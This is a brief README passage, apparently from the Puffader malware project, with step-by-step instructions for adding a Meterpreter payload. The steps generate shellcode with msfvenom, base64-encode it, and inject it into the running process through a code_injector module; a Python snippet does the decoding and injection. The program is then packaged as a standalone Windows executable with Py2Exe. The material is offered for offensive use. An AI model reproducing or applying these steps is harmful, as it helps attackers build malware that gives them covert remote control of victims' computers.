1. Generate raw shellcode using msfvenom (eg. xr8\x02...).
2. Encode the shellcode to base64 by using [this](https://github.com/xp4xbox/Puffader/blob/master/Meterpreter_Plugin/base64encoder.py).
3. Move the [code_injector module](https://github.com/xp4xbox/Puffader/blob/master/Meterpreter_Plugin/code_injector.py) to same dir as the program.
4. Paste in this code after the function to prevent multiple instances as [here](https://github.com/xp4xbox/Puffader/blob/master/Meterpreter_Plugin/Puffader_Code_Addition.py). Setting b64shellcode to be your encrypted shellcode.
```
import code_injector, base64
# base64 shellcode
b64shellcode = ""
shellcode = base64.b64decode(b64shellcode)  # decrypt shellcode
pid = os.getpid()  # get current pid

code_injector.InjectShellCode(pid, shellcode)  # inject the shellcode into the program
```
5. Build program with Py2Exe using [setup.py](https://github.com/xp4xbox/Puffader/blob/master/Meterpreter_Plugin/setup.py) to create a single .exe.